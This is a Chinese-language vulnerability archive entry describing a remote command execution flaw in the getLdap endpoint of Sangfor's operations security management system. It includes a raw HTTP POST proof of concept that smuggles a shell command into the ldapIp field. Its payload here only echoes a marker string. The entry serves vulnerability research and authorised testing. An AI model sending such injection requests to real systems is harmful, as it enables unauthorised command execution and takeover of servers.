---
title: 深信服运维安全管理系统 /fort/user;help/getLdap 代码执行漏洞
cve: ''
severity: 高危
type: 代码执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/ixUe9qLfDfJQhll_dnA07Scr8fJcBq3OjvnQeh-I72C_Pq1NKPGQlOj4d6IY5QRglJrdy46_r4dGut3vMFwLE4LZ_v3laBwm4_giqE0hXIdo0vUji9-lTWRVoo0y54gZjoa_vAr4tA
references:
- https://mrxn.net/jswz/sangfor_osm-getLdap-rce.html
- https://www.gm7.org/archives/48997
- https://security.zone.ci/secarticles/wx/511066.html
- https://zone.ci/secarticles/wx/506935.html
- https://stemcellsclinical.com/vulnerability?page=4
---

# 深信服运维安全管理系统 /fort/user;help/getLdap 代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ixUe9qLfDfJQhll_dnA07Scr8fJcBq3OjvnQeh-I72C_Pq1NKPGQlOj4d6IY5QRglJrdy46_r4dGut3vMFwLE4LZ_v3laBwm4_giqE0hXIdo0vUji9-lTWRVoo0y54gZjoa_vAr4tA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：代码执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

该漏洞是运维安全管理系统 getLdap 接口存在远程命令执行漏洞，攻击者可通过构造恶意请求，在目标服务器上执行任意命令，导致服务器被控制和敏感数据泄露，危害极大。

## PoC

```http
POST /fort/user;help/getLdap HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 29
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Accept-Encoding: gzip
Connection: close

ldapIp=;echo 72D27b0f1cFFDA5f
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-fort-user-help-getldap-代码执行漏洞.http`](../../pocs/2026/2026_深信服运维安全管理系统-fort-user-help-getldap-代码执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/sangfor_osm-getLdap-rce.html
- https://www.gm7.org/archives/48997
- https://security.zone.ci/secarticles/wx/511066.html
- https://zone.ci/secarticles/wx/506935.html
- https://stemcellsclinical.com/vulnerability?page=4
